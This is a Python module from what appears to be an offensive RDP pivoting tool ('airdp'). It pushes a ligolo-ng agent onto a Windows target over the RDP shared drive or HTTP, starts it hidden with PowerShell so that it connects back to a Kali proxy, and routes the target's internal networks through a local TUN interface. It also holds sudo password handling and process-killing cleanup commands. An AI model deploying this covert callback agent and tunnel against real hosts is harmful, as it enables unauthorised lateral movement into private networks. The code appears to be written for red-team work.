import getpass
import os
import re
import shutil
import socket
import subprocess
import sys
import time
import urllib.request
import uuid
import zipfile
from pathlib import Path

from .agent import AgentClient
from .rdprelay import RdpTcpRelay
from .util import AGENT_EXE, PROJECT_DIR, detect_kali_ip, ensure_dirs, parse_target, pid_alive, ps_quote, read_json, session_dir, tail, write_json_atomic

AGENT_URL = (
    "https://github.com/nicocha30/ligolo-ng/releases/download/v0.9.2/"
    "ligolo-ng_agent_0.9.2_windows_amd64.zip"
)


def find_proxy_bin(explicit=None):
    if explicit:
        return explicit
    env = os.environ.get("AIRDP_LIGOLO_PROXY")
    if env:
        return env
    for cand in [
        str(Path.home() / "tool" / "ligolo" / "proxy"),
        str(PROJECT_DIR / "tools" / "proxy"),
        shutil.which("ligolo-proxy") or "",
    ]:
        if cand and Path(cand).is_file():
            return cand
    raise RuntimeError("ligolo proxy binary not found; pass --proxy-bin PATH")


def ensure_agent_exe(explicit=None):
    if explicit:
        p = Path(explicit).expanduser()
        if not p.is_file():
            raise RuntimeError(f"agent exe not found: {p}")
        return p
    if AGENT_EXE.is_file() and AGENT_EXE.stat().st_size > 0:
        return AGENT_EXE
    AGENT_EXE.parent.mkdir(parents=True, exist_ok=True)
    tmp_zip = PROJECT_DIR / "tools" / f"agent-win-{uuid.uuid4().hex[:8]}.zip"
    try:
        req = urllib.request.Request(AGENT_URL, headers={"User-Agent": "AirDP"})
        with urllib.request.urlopen(req, timeout=60) as r:
            data = r.read()
        if len(data) < 1024:
            raise RuntimeError("agent archive too small")
        expected = (os.environ.get("AIRDP_SHA256_AGENT_WIN_ZIP") or "").strip().lower()
        if expected:
            import hashlib

            actual = hashlib.sha256(data).hexdigest()
            if actual != expected:
                raise RuntimeError(f"sha256 mismatch for agent archive: {actual} != {expected}")
        tmp_zip.write_bytes(data)
        extracted = False
        with zipfile.ZipFile(tmp_zip) as z:
            for name in z.namelist():
                if name.lower().endswith("agent.exe"):
                    with z.open(name) as src, open(AGENT_EXE, "wb") as dst:
                        shutil.copyfileobj(src, dst)
                    extracted = True
        if not extracted or not AGENT_EXE.is_file() or AGENT_EXE.stat().st_size < 1024:
            raise RuntimeError("failed to fetch ligolo Windows agent")
        return AGENT_EXE
    finally:
        try:
            tmp_zip.unlink()
        except Exception:
            pass


def _copy_agent_to_share(target, explicit=None):
    src = ensure_agent_exe(explicit)
    try:
        from . import security

        security.verify_tool(src)
    except Exception:
        raise
    d, share = ensure_dirs(target)
    dst = share / "tools" / "agent.exe"
    if not dst.exists() or dst.stat().st_size != src.stat().st_size:
        shutil.copy2(src, dst)
    return src, dst


def ensure_relay_exe():
    p = PROJECT_DIR / "tools" / "airdp-relay.exe"
    if not p.is_file() or p.stat().st_size == 0:
        raise RuntimeError("airdp-relay.exe missing; build it with: cd %s/relay && GOOS=windows GOARCH=amd64 go build -o ../tools/airdp-relay.exe airdp-relay.go" % PROJECT_DIR)
    return p


def _copy_relay_to_share(target):
    src = ensure_relay_exe()
    try:
        from . import security

        security.verify_tool(src)
    except Exception:
        raise
    d, share = ensure_dirs(target)
    dst = share / "tools" / "airdp-relay.exe"
    if not dst.exists() or dst.stat().st_size != src.stat().st_size:
        shutil.copy2(src, dst)
    return src, dst


def probe_reverse(target, kali_ip, timeout_ms=3000):
    import threading

    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        return False
    family = socket.AF_INET6 if ":" in str(kali_ip) else socket.AF_INET
    srv = socket.socket(family, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        srv.bind((kali_ip, 0))
    except OSError:
        try:
            srv.close()
        except Exception:
            pass
        srv = socket.socket(family, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(("::" if family == socket.AF_INET6 else "0.0.0.0", 0))
    srv.listen(1)
    srv.settimeout(0.2)
    port = srv.getsockname()[1]
    accepted = {"ok": False}

    def acceptor():
        end = time.time() + timeout_ms / 1000.0 + 2.0
        while time.time() < end:
            try:
                c, _ = srv.accept()
                accepted["ok"] = True
                c.close()
                return
            except socket.timeout:
                continue
            except Exception:
                return

    t = threading.Thread(target=acceptor, daemon=True)
    t.start()
    ps = (
        "try { $c = New-Object System.Net.Sockets.TcpClient; "
        f"$ar = $c.BeginConnect({ps_quote(kali_ip)}, {int(port)}, $null, $null); "
        f"if ($ar.AsyncWaitHandle.WaitOne({int(timeout_ms)})) {{ $c.EndConnect($ar); $c.Close(); Write-Output 'AIRDP_OK' }} "
        "else { $c.Close(); Write-Output 'AIRDP_FAIL' } } "
        "catch { Write-Output 'AIRDP_FAIL' }"
    )
    try:
        resp = client.exec(ps, timeout=(timeout_ms / 1000.0) + 8.0)
        ok = "AIRDP_OK" in (resp.get("out") or "")
    except Exception:
        ok = False
    t.join(timeout=1.0)
    try:
        srv.close()
    except Exception:
        pass
    return ok or accepted["ok"]


def _sudo_passwordless():
    if os.geteuid() == 0:
        return True
    r = subprocess.run(
        ["sudo", "-n", "true"],
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        start_new_session=True,
    )
    return r.returncode == 0


def pivot_paths(target):
    d = session_dir(target)
    return {
        "dir": d,
        "state": d / "pivot.json",
        "log": d / "logs" / "pivot.log",
        "stop": d / "pivot.stop",
        "ligdir": d / "ligolo",
    }


def pivot_status(target):
    p = pivot_paths(target)
    st = read_json(p["state"], {}) or {}
    if not st:
        return {}
    st["alive"] = pid_alive(st.get("pid"))
    return st


def _write_ligolo_config(ligdir):
    ligdir.mkdir(parents=True, exist_ok=True)
    cfg = ligdir / "ligolo-ng.yaml"
    text = (
        "proxy:\n"
        f"    historyfile: {ligdir / 'ligolo-ng.history'}\n"
        "    maxinflight: 4096\n"
        f"    selfcertcache: {ligdir / 'certs'}\n"
        "web:\n"
        "    enabled: false\n"
    )
    cfg.write_text(text, encoding="utf-8")
    return cfg


class PivotDaemon:
    def __init__(self, args):
        self.args = args
        self.target = args.target
        self.interface = args.interface
        self.laddr = args.laddr
        self.kali_ip = args.kali_ip
        self.proxy_port = args.port
        self.agent_timeout = args.agent_timeout
        self.proxy_bin = find_proxy_bin(args.proxy_bin)
        self.sudo_mode = getattr(args, "sudo_mode", "root")
        self.mode = getattr(args, "mode", "reverse")
        self.bind_port = getattr(args, "bind_port", 11443)
        self.sudo_pw = None
        self.relay = None
        self.agent_id = ""
        self.paths = pivot_paths(self.target)
        self.log_path = self.paths["log"]
        self.stop_flag = False
        self.buf = ""
        self.segment = ""
        self.clean_tail = ""
        self.p = None
        self.eof = False
        self.status = "starting"
        self.error = ""

    def log(self, msg):
        line = f"[{time.strftime('%H:%M:%S')}] {msg}\n"
        self.paths["log"].parent.mkdir(parents=True, exist_ok=True)
        with open(self.log_path, "a", encoding="utf-8") as f:
            f.write(line)
        try:
            sys.stdout.write(line)
            sys.stdout.flush()
        except Exception:
            pass

    def setstate(self, status, **extra):
        self.status = status
        if status == "failed" and extra.get("error"):
            self.error = extra["error"]
        if extra.get("agent_id"):
            self.agent_id = extra["agent_id"]
        state = {
            "pid": os.getpid(),
            "target": self.target,
            "interface": self.interface,
            "laddr": self.laddr,
            "kali_ip": self.kali_ip,
            "port": self.proxy_port,
            "mode": self.mode,
            "bind_port": self.bind_port,
            "agent_id": self.agent_id,
            "log": str(self.log_path),
            "status": status,
            "error": self.error,
            "updated": time.time(),
        }
        state.update(extra)
        write_json_atomic(self.paths["state"], state)
        self.log(f"status={status}" + (f" {extra}" if extra else ""))

    def _sanitize(self, text):
        text = re.sub(r"\x1b\[[0-9;?]*[A-Za-z]", "", text)
        text = re.sub(r"\x1b\][^\x07]*\x07", "", text)
        text = text.replace("\x1b7", "").replace("\x1b8", "").replace("\r", "")
        return text

    def pump(self, pattern=None, timeout=5.0):
        end = time.time() + timeout
        rx = re.compile(pattern) if pattern else None
        while True:
            if rx:
                m = rx.search(self.buf)
                if m:
                    consumed = self.buf[: m.end()]
                    self.buf = self.buf[m.end() :]
                    self.segment += self._sanitize(consumed)
                    self.clean_tail = (self.clean_tail + self._sanitize(consumed))[-8000:]
                    return m
            if time.time() >= end:
                return None
            try:
                chunk = self.p.read_nonblocking(8192, timeout=0.1)
            except Exception as e:
                if e.__class__.__name__ == "EOF":
                    self.eof = True
                    self.log(f"pump: EOF (buf={self.buf[-200:]!r})")
                    return None
                if e.__class__.__name__ == "TIMEOUT":
                    continue
                self.eof = True
                self.log(f"pump: {e.__class__.__name__}: {e}")
                return None
            if chunk is None:
                continue
            if not chunk:
                self.eof = True
                return None
            self.buf += chunk
            if "\x1b[6n" in chunk:
                try:
                    self.p.send("\x1b[1;1R")
                except Exception:
                    pass
            if len(self.buf) > 80000:
                self.buf = self.buf[-40000:]

    def reset_segment(self):
        self.segment = ""

    def _routes_backup_path(self):
        return self.paths["dir"] / "routes_backup.json"

    def _capture_routes(self):
        routes = {}
        try:
            rr = subprocess.run(["ip", "-o", "route", "show"], capture_output=True, text=True)
            for line in rr.stdout.splitlines():
                toks = line.split()
                if len(toks) < 3 or "dev" not in toks:
                    continue
                try:
                    dev = toks[toks.index("dev") + 1]
                except Exception:
                    continue
                if dev == self.interface:
                    continue
                routes[toks[0]] = toks
        except Exception:
            routes = {}
        try:
            write_json_atomic(
                self._routes_backup_path(),
                {"interface": self.interface, "routes": routes, "updated": time.time()},
                mode=0o600,
            )
        except Exception:
            pass
        return routes

    def _restore_routes(self):
        data = read_json(self._routes_backup_path(), {}) or {}
        routes = data.get("routes") or {}
        if not isinstance(routes, dict):
            return
        current = {}
        try:
            rr = subprocess.run(["ip", "-o", "route", "show"], capture_output=True, text=True)
            for line in rr.stdout.splitlines():
                toks = line.split()
                if len(toks) >= 3:
                    current[toks[0]] = toks
        except Exception:
            current = {}
        for cidr, toks in routes.items():
            if not isinstance(toks, list) or not toks:
                continue
            cur = current.get(str(cidr))
            if cur is not None:
                try:
                    dev = cur[cur.index("dev") + 1] if "dev" in cur else ""
                except Exception:
                    dev = ""
                if dev != self.interface:
                    self.log(f"route {cidr} modifiée hors tunnel, non restaurée")
                    continue
            try:
                self._privileged(["ip", "route", "replace"] + [str(x) for x in toks])
            except Exception:
                pass

    def _privileged(self, argv):
        if os.geteuid() == 0:
            return subprocess.run(argv, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        if self.sudo_mode == "nopass":
            return subprocess.run(["sudo", "-n"] + argv, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        if self.sudo_pw:
            return subprocess.run(
                ["sudo", "-S", "-p", "", "-k"] + argv,
                input=(self.sudo_pw + "\n").encode(),
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
        return None

    def run(self):
        if self.sudo_mode == "prompt":
            line = sys.stdin.readline()
            if not line:
                self.error = "missing sudo password on daemon stdin"
                self.setstate("failed", error=self.error)
                self.log(self.error)
                return
            self.sudo_pw = line.rstrip("\n")
        self.log(f"pivot daemon start target={self.target} iface={self.interface} laddr={self.laddr}")
        attempts = 0
        try:
            max_retries = int(os.environ.get("AIRDP_PIVOT_RECONNECT_RETRIES", "3") or 3)
        except Exception:
            max_retries = 3
        try:
            while not self.stop_flag:
                try:
                    self._run()
                    break
                except Exception as e:
                    self.error = str(e)
                    self.log(f"pivot error: {e}")
                    if self.stop_flag or self.paths["stop"].exists() or attempts >= max(0, max_retries):
                        try:
                            self.setstate("failed", error=self.error)
                        except Exception:
                            pass
                        break
                    attempts += 1
                    try:
                        from . import metrics

                        metrics.inc("pivot.reconnect")
                    except Exception:
                        pass
                    self.log(f"tentative de reconnexion ligolo {attempts}/{max_retries}")
                    try:
                        if self.relay is not None:
                            self.relay.stop()
                            self.relay = None
                    except Exception:
                        pass
                    if self.p is not None:
                        try:
                            self.p.close(force=True)
                        except Exception:
                            pass
                        self.p = None
                    self.buf = ""
                    self.segment = ""
                    self.eof = False
                    try:
                        c = AgentClient(self.target)
                        if c.alive(max_age=5.0):
                            c.exec(
                                "Get-Process -Name airdp-agent,airdp-relay -ErrorAction SilentlyContinue "
                                "| Stop-Process -Force -ErrorAction SilentlyContinue",
                                timeout=5.0,
                            )
                    except Exception:
                        pass
                    time.sleep(min(10.0, 2.0 * attempts))
        finally:
            self.cleanup()

    def _run(self):
        import pexpect

        d, share = ensure_dirs(self.target)
        agent_src, _ = _copy_agent_to_share(self.target, self.args.agent_exe)
        agent_sz = agent_src.stat().st_size
        relay_sz = 0
        if self.mode == "rdp":
            relay_src, _ = _copy_relay_to_share(self.target)
            relay_sz = relay_src.stat().st_size
            rt = share / "rt"
            shutil.rmtree(rt, ignore_errors=True)
            rt.mkdir(parents=True, exist_ok=True)
        cfg = _write_ligolo_config(self.paths["ligdir"])
        certs = self.paths["ligdir"] / "certs"
        certs.mkdir(parents=True, exist_ok=True)

        base = [
            self.proxy_bin,
            "-config",
            str(cfg),
            "-laddr",
            self.laddr,
            "-selfcert",
            "-nobanner",
        ]
        env = os.environ.copy()
        env["LC_ALL"] = "C"
        env["TERM"] = "xterm"
        if self.sudo_mode == "root":
            cmd = base
        elif self.sudo_mode == "nopass":
            cmd = ["sudo", "-n"] + base
        elif self.sudo_mode == "prompt":
            if not self.sudo_pw:
                raise RuntimeError("sudo password missing")
            subprocess.run(["sudo", "-k"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            cmd = ["sudo", "-S", "-p", "SUDOPASSWORD:"] + base
        else:
            raise RuntimeError("invalid sudo mode: " + str(self.sudo_mode))
        self.p = pexpect.spawn(
            cmd[0],
            cmd[1:],
            cwd=str(self.paths["ligdir"]),
            env=env,
            encoding="utf-8",
            codec_errors="replace",
            timeout=10,
        )
        self.setstate("starting")
        READY = r"Listening on|ligolo-ng » "
        INTERACTIVE = r"\(y/N\)|\(Y/n\)|\? "
        if self.sudo_mode == "prompt":
            m = self.pump(READY + r"|SUDOPASSWORD:|" + INTERACTIVE, timeout=20)
            if not m:
                self.log(f"pump1 buf={self.buf!r} eof={self.eof}")
                raise RuntimeError("ligolo proxy did not start: " + tail(self.log_path, 5))
            if m.group(0) == "SUDOPASSWORD:":
                self.p.sendline(self.sudo_pw)
                m = self.pump(READY + r"|" + INTERACTIVE, timeout=20)
                if not m:
                    self.log(f"pump2 buf={self.buf!r} eof={self.eof} segment={self.segment[-500:]!r}")
                    raise RuntimeError("ligolo proxy did not start after sudo: " + tail(self.log_path, 10))
        else:
            m = self.pump(READY + r"|" + INTERACTIVE, timeout=20)
            if not m:
                raise RuntimeError("ligolo proxy did not start: " + tail(self.log_path, 5))
        for _ in range(5):
            if m and re.search(INTERACTIVE, m.group(0)):
                self.p.sendline("N")
                m = self.pump(READY + r"|" + INTERACTIVE, timeout=15)
            else:
                break
        if not m or not re.search(READY, m.group(0)):
            raise RuntimeError("ligolo proxy did not start: " + tail(self.log_path, 5))
        self.setstate("listening")

        client = AgentClient(self.target)
        if not client.alive(max_age=10.0):
            raise RuntimeError("Windows RDP agent is not responding; run 'airdp up' / 'airdp connect' first")

        kill_helpers = (
            "Get-Process -Name airdp-agent,airdp-relay -ErrorAction SilentlyContinue "
            "| Stop-Process -Force -ErrorAction SilentlyContinue; "
            "Start-Sleep -Milliseconds 150; "
        )
        agent_dst_decl = "$dst = Join-Path $env:TEMP 'airdp-agent.exe'; "
        http_agent = False
        if self.mode != "rdp":
            try:
                from .transfer import http_push_file, win_temp_dir

                win_tmp = win_temp_dir(client)
                http_push_file(
                    client,
                    self.target,
                    str(agent_src),
                    win_tmp + "airdp-agent.exe",
                    kali_ip=self.kali_ip,
                    timeout=180.0,
                )
                http_agent = True
                self.log("agent uploaded over direct HTTP")
            except Exception as e:
                self.log(f"http agent upload unavailable: {e}")
        if http_agent:
            copy_agent = agent_dst_decl
        else:
            copy_agent = (
                agent_dst_decl
                + "$need = $true; if (Test-Path -LiteralPath $dst) { try { if ((Get-Item -LiteralPath $dst).Length -eq " + str(agent_sz) + ") { $need = $false } } catch {} }; "
                "if ($need) { Copy-Item -LiteralPath '\\\\tsclient\\airdp\\tools\\agent.exe' -Destination $dst -Force }; "
            )
        if self.mode == "reverse":
            connect = f"{self.kali_ip}:{self.proxy_port}"
            ps_cmd = kill_helpers + copy_agent + (
                "Start-Process -FilePath $dst -ArgumentList @('-connect'," + ps_quote(connect) + ",'-ignore-cert','-retry') -WindowStyle Hidden"
            )
        elif self.mode == "bind":
            ps_cmd = kill_helpers + copy_agent + (
                "Start-Process -FilePath $dst -ArgumentList @('-bind'," + ps_quote(f"0.0.0.0:{int(self.bind_port)}") + ",'-ignore-cert') -WindowStyle Hidden"
            )
        elif self.mode == "rdp":
            if self.relay is None:
                lhost = self.laddr.rsplit(":", 1)[0].strip("[]")
                proxy_host = "127.0.0.1" if lhost in ("0.0.0.0", "", "::") else lhost
                self.relay = RdpTcpRelay(share / "rt", proxy_host, self.proxy_port, log=self.log)
                self.relay.start()
            ps_cmd = kill_helpers + (
                "$relay = Join-Path $env:TEMP 'airdp-relay.exe'; "
                "$needR = $true; if (Test-Path -LiteralPath $relay) { try { if ((Get-Item -LiteralPath $relay).Length -eq " + str(relay_sz) + ") { $needR = $false } } catch {} }; "
                "if ($needR) { Copy-Item -LiteralPath '\\\\tsclient\\airdp\\tools\\airdp-relay.exe' -Destination $relay -Force }; "
                f"Start-Process -FilePath $relay -ArgumentList @('-listen','127.0.0.1:{self.bind_port}','-share','\\\\tsclient\\airdp\\rt','-segment','1048576','-max-segments','16','-chunk','32768') -WindowStyle Hidden; "
                "Start-Sleep -Milliseconds 200; "
            ) + copy_agent + (
                f"Start-Process -FilePath $dst -ArgumentList @('-connect','127.0.0.1:{self.bind_port}','-ignore-cert','-retry') -WindowStyle Hidden"
            )
        else:
            raise RuntimeError("invalid transport mode: " + str(self.mode))

        self.setstate("deploying")
        try:
            resp = client.exec(ps_cmd, timeout=240.0)
            if not resp.get("ok"):
                raise RuntimeError("agent deploy failed: " + (resp.get("err") or resp.get("out") or ""))
        except Exception as e:
            raise RuntimeError(f"failed to start ligolo agent over RDP: {e}")

        if self.mode == "rdp":
            deadline = time.time() + 10.0
            while not (share / "rt" / "win.pid").exists() and time.time() < deadline:
                time.sleep(0.1)
            if not (share / "rt" / "win.pid").exists():
                raise RuntimeError("Windows RDP relay did not start (airdp-relay.exe)")

        self.reset_segment()
        if self.mode == "bind":
            time.sleep(1.0)
            target_host = parse_target(self.target)["host"]
            self.p.sendline(f"connect_agent --ip {target_host}:{int(self.bind_port)} --ignore-cert")
            if not self.pump(r"Agent connected[^\n]*|error[^\n]*", timeout=self.agent_timeout):
                raise RuntimeError(
                    f"bind agent did not connect on {target_host}:{self.bind_port}; check Windows firewall for inbound TCP/{self.bind_port}"
                )
            if "Agent connected" not in self.segment:
                clean = re.sub(r"\s+", " ", self._sanitize(self.segment)).strip()
                raise RuntimeError("bind connection failed: " + clean[-300:])
        else:
            if not self.pump(r"Agent joined[^\n]*", timeout=self.agent_timeout):
                detail = ""
                if self.mode == "reverse":
                    detail = f"; verify the Windows host can reach {self.kali_ip}:{self.proxy_port} (otherwise use --mode rdp or --mode bind)"
                else:
                    detail = "; RDP tunnel did not carry the ligolo handshake"
                raise RuntimeError(f"agent did not connect{detail}")
        m = re.search(r"id=([0-9a-fA-F]+)", self.segment)
        agent_id = m.group(1) if m else ""
        self.setstate("configuring", agent_id=agent_id, transport=self.mode)

        self.p.sendline("session")
        if not self.pump(r"Specify a session", timeout=10):
            raise RuntimeError("could not select ligolo session: " + self.segment[-300:])
        self.p.send("\r")
        if not self.pump(r"Agent : .*?» ", timeout=10):
            raise RuntimeError("session selection failed: " + self.segment[-300:])

        existing_routes = self._capture_routes()

        self.reset_segment()
        self.p.sendline(f"autoroute --interface {self.interface}")
        m = self.pump(r"Select routes to add|error:|no routes|no route", timeout=10)
        if not m:
            raise RuntimeError("autoroute did not respond: " + self.segment[-300:])
        if "Select routes to add" in self.segment:
            self.p.send("\x1b[C")
            time.sleep(0.25)
            self.p.send("\r")
            m2 = self.pump(r"Start the tunnel\?|error:", timeout=10)
            if not m2:
                raise RuntimeError("route selection did not complete: " + self.segment[-300:])
            if "Start the tunnel?" in self.segment:
                self.p.send("y\r")
                self.pump(r"Starting tunnel|error:", timeout=20)
                time.sleep(0.4)
                self.pump(None, 0.4)
        seg = self.segment
        bad = re.search(r"(?im)^\s*error:\s*(.+)$", seg)
        if bad:
            raise RuntimeError("autoroute failed: " + bad.group(1).strip())
        if "unable to" in seg and "Tuntap" in seg:
            raise RuntimeError("autoroute failed: unable to create TUN interface (need root/sudo)")
        if "Starting tunnel" not in seg:
            clean = re.sub(r"\s+", " ", self._sanitize(seg)).strip()
            raise RuntimeError("autoroute did not start a tunnel: " + clean[-300:])
        if existing_routes:
            try:
                cur = subprocess.run(["ip", "-o", "route", "show"], capture_output=True, text=True)
                for line in cur.stdout.splitlines():
                    toks = line.split()
                    if len(toks) < 3:
                        continue
                    if "dev" in toks:
                        try:
                            dev = toks[toks.index("dev") + 1]
                        except Exception:
                            dev = ""
                        if dev == self.interface and toks[0] in existing_routes:
                            orig = existing_routes[toks[0]]
                            try:
                                self._privileged(["ip", "route", "replace"] + orig)
                                self.log(f"route existante conservée hors tunnel: {toks[0]}")
                            except Exception:
                                pass
            except Exception:
                pass
        self.setstate("ready")

        cmd_file = self.paths["dir"] / "ligolo_cmd"
        out_file = self.paths["dir"] / "ligolo_cmd.out"
        while not self.stop_flag:
            if self.paths["stop"].exists():
                break
            if not pid_alive(self.p.pid):
                raise RuntimeError("ligolo proxy exited unexpectedly")
            if cmd_file.exists():
                try:
                    cmdline = cmd_file.read_text(errors="replace").strip()
                    try:
                        cmd_file.unlink()
                    except Exception:
                        pass
                    if cmdline:
                        self.p.sendline(cmdline)
                        self.pump(None, 1.0)
                        text = self._sanitize(self.buf)
                        self.buf = ""
                        tmp_out = out_file.with_suffix(".tmp")
                        tmp_out.write_text(text, encoding="utf-8")
                        os.replace(tmp_out, out_file)
                    else:
                        out_file.write_text("", encoding="utf-8")
                except Exception as e:
                    try:
                        out_file.write_text("error: " + str(e), encoding="utf-8")
                    except Exception:
                        pass
            self.pump(None, 0.25)

        try:
            self.p.sendline("exit")
            self.pump(None, 1.0)
        except Exception:
            pass

    def cleanup(self):
        try:
            if self.mode == "rdp":
                try:
                    (session_dir(self.target) / "share" / "rt" / "stop").write_text("stop", encoding="utf-8")
                except Exception:
                    pass
            try:
                c = AgentClient(self.target)
                if c.alive(max_age=8.0):
                    c.exec(
                        "Get-Process -Name airdp-agent,airdp-relay -ErrorAction SilentlyContinue "
                        "| Stop-Process -Force -ErrorAction SilentlyContinue",
                        timeout=5.0,
                    )
            except Exception:
                pass
            if self.relay is not None:
                try:
                    self.relay.stop()
                except Exception:
                    pass
            if self.p is not None:
                try:
                    self.p.close(force=True)
                except Exception:
                    pass
        finally:
            try:
                if self.paths["stop"].exists():
                    self.paths["stop"].unlink()
            except Exception:
                pass
            try:
                self._privileged(["ip", "link", "del", self.interface])
            except Exception:
                pass
            try:
                self._restore_routes()
                self.log("routes sauvegardées restaurées")
            except Exception:
                pass
            if self.status not in ("failed", "stopped"):
                self.setstate("stopped")
            elif self.status == "failed":
                try:
                    st = read_json(self.paths["state"], {}) or {}
                    st["pid"] = 0
                    st["updated"] = time.time()
                    write_json_atomic(self.paths["state"], st)
                except Exception:
                    pass
            self.log("pivot daemon exit")


_SUDO_PW_CACHE = None

def pivot_up(target, interface="airdp", port=11601, laddr=None, kali_ip=None, agent_timeout=45, proxy_bin=None, agent_exe=None, proxy_timeout=300, mode="auto", bind_port=11443, _fallback=False):
    global _SUDO_PW_CACHE
    from .agent import AgentClient

    requested_mode = mode
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows RDP agent is not responding; run 'airdp up' / 'airdp connect' first")
    if laddr is not None:
        parts = laddr.rsplit(":", 1)
        lhost = parts[0]
        lport = parts[1] if len(parts) == 2 else ""
        if lport.isdigit():
            port = int(lport)
        laddr = f"{lhost}:{port}"
    else:
        laddr = f"0.0.0.0:{port}"
    if kali_ip is None:
        kali_ip = detect_kali_ip(target)
    if mode == "auto":
        lhost = laddr.rsplit(":", 1)[0].strip("[]")
        loopback = lhost in ("127.0.0.1", "::1", "localhost")
        if not loopback and probe_reverse(target, kali_ip):
            mode = "reverse"
            print(f"[*] reverse connectivity OK (Windows -> {kali_ip}); using reverse ligolo", flush=True)
        else:
            mode = "rdp"
            print("[*] Windows cannot initiate to Kali; using ligolo over the RDP shared-drive tunnel", flush=True)
    sudo_pw = None
    if os.geteuid() == 0:
        sudo_mode = "root"
    elif _sudo_passwordless():
        sudo_mode = "nopass"
    else:
        if _SUDO_PW_CACHE:
            sudo_pw = _SUDO_PW_CACHE
            sudo_mode = "prompt"
        else:
            if not sys.stdin.isatty():
                raise RuntimeError("sudo password is required to create the TUN interface (run from a terminal)")
            sudo_pw = getpass.getpass("[sudo] password for ligolo TUN interface: ")
            if not sudo_pw:
                raise RuntimeError("sudo password required")
            _SUDO_PW_CACHE = sudo_pw
            sudo_mode = "prompt"
    _copy_agent_to_share(target, agent_exe)
    p = pivot_paths(target)
    st = pivot_status(target)
    if st.get("alive"):
        pivot_down(target)
    elif st.get("status") == "ready" and st.get("pid"):
        pass

    d = session_dir(target)
    try:
        (d / "pivot.stop").unlink()
    except Exception:
        pass
    try:
        (d / "logs").mkdir(parents=True, exist_ok=True)
        with open(p["log"], "w", encoding="utf-8") as f:
            f.write("")
    except Exception:
        pass

    cmd = [
        sys.executable,
        str(PROJECT_DIR / "airdp"),
        "_pivotd",
        "--target",
        target,
        "--interface",
        interface,
        "--laddr",
        laddr,
        "--port",
        str(port),
        "--kali-ip",
        kali_ip,
        "--agent-timeout",
        str(agent_timeout),
        "--proxy-bin",
        str(find_proxy_bin(proxy_bin)),
        "--sudo-mode",
        sudo_mode,
        "--mode",
        mode,
        "--bind-port",
        str(bind_port),
    ]
    if agent_exe:
        cmd += ["--agent-exe", str(agent_exe)]
    init_state = {
        "pid": 0,
        "target": target,
        "interface": interface,
        "laddr": laddr,
        "kali_ip": kali_ip,
        "port": port,
        "mode": mode,
        "bind_port": bind_port,
        "log": str(p["log"]),
        "status": "starting",
        "error": "",
        "updated": time.time(),
    }
    write_json_atomic(p["state"], init_state)
    proc = subprocess.Popen(
        cmd,
        stdin=subprocess.PIPE if sudo_pw is not None else subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        start_new_session=True,
    )
    if sudo_pw is not None:
        try:
            proc.stdin.write((sudo_pw + "\n").encode())
            proc.stdin.close()
        except Exception:
            pass
    init_state["pid"] = proc.pid
    write_json_atomic(p["state"], init_state)

    def finish_or_fallback(reason):
        global _SUDO_PW_CACHE
        if requested_mode == "auto" and mode == "reverse" and not _fallback:
            print(f"[!] {reason}; bascule automatique sur le tunnel RDP...", flush=True)
            try:
                pivot_down(target)
            except Exception:
                pass
            return pivot_up(
                target,
                interface=interface,
                port=port,
                laddr=laddr,
                kali_ip=kali_ip,
                agent_timeout=agent_timeout,
                proxy_bin=proxy_bin,
                agent_exe=agent_exe,
                proxy_timeout=proxy_timeout,
                mode="rdp",
                bind_port=bind_port,
                _fallback=True,
            )
        _SUDO_PW_CACHE = None
        raise RuntimeError(reason)

    deadline = time.time() + proxy_timeout
    last = None
    while time.time() < deadline:
        st = pivot_status(target)
        status = st.get("status")
        if status != last:
            last = status
            print(f"[*] pivot: {status}" + (f" ({st.get('error')})" if st.get("error") else ""), flush=True)
        if status == "ready":
            _SUDO_PW_CACHE = None
            print(f"[+] pivot ready: interface={interface} tunnel via {kali_ip}:{port} mode={mode}")
            return st
        if status == "failed":
            return finish_or_fallback("pivot failed: " + str(st.get("error") or "unknown error"))
        if status == "stopped" and st.get("pid") == proc.pid:
            return finish_or_fallback("pivot stopped unexpectedly: " + str(st.get("error") or ""))
        if proc.poll() is not None and not pid_alive(st.get("pid")):
            if status not in ("ready",):
                return finish_or_fallback("pivot daemon exited unexpectedly; see " + str(p["log"]))
        time.sleep(0.4)
    return finish_or_fallback("pivot timed out; see " + str(p["log"]))


def send_proxy_command(target, command, timeout=10.0):
    st = pivot_status(target)
    if not st.get("alive") or st.get("status") != "ready":
        raise RuntimeError("pivot non actif")
    p = pivot_paths(target)
    cmd_file = p["dir"] / "ligolo_cmd"
    out_file = p["dir"] / "ligolo_cmd.out"
    try:
        out_file.unlink()
    except Exception:
        pass
    cmd_file.write_text(command, encoding="utf-8")
    deadline = time.time() + timeout
    while time.time() < deadline:
        if out_file.exists():
            time.sleep(0.05)
            try:
                text = out_file.read_text(errors="replace")
            except Exception:
                text = ""
            try:
                out_file.unlink()
            except Exception:
                pass
            return text
        time.sleep(0.1)
    try:
        cmd_file.unlink()
    except Exception:
        pass
    raise RuntimeError("timeout en attente du proxy ligolo")


def pivot_down(target):
    p = pivot_paths(target)
    st = pivot_status(target)
    pid = st.get("pid")
    if not pid_alive(pid):
        try:
            (p["state"]).unlink()
        except Exception:
            pass
        return False
    try:
        p["stop"].write_text("stop", encoding="utf-8")
    except Exception:
        pass
    for _ in range(40):
        if not pid_alive(pid):
            break
        time.sleep(0.2)
    if pid_alive(pid):
        try:
            os.kill(int(pid), 15)
        except Exception:
            pass
        for _ in range(10):
            if not pid_alive(pid):
                break
            time.sleep(0.1)
    if pid_alive(pid):
        try:
            os.kill(int(pid), 9)
        except Exception:
            pass
    return True
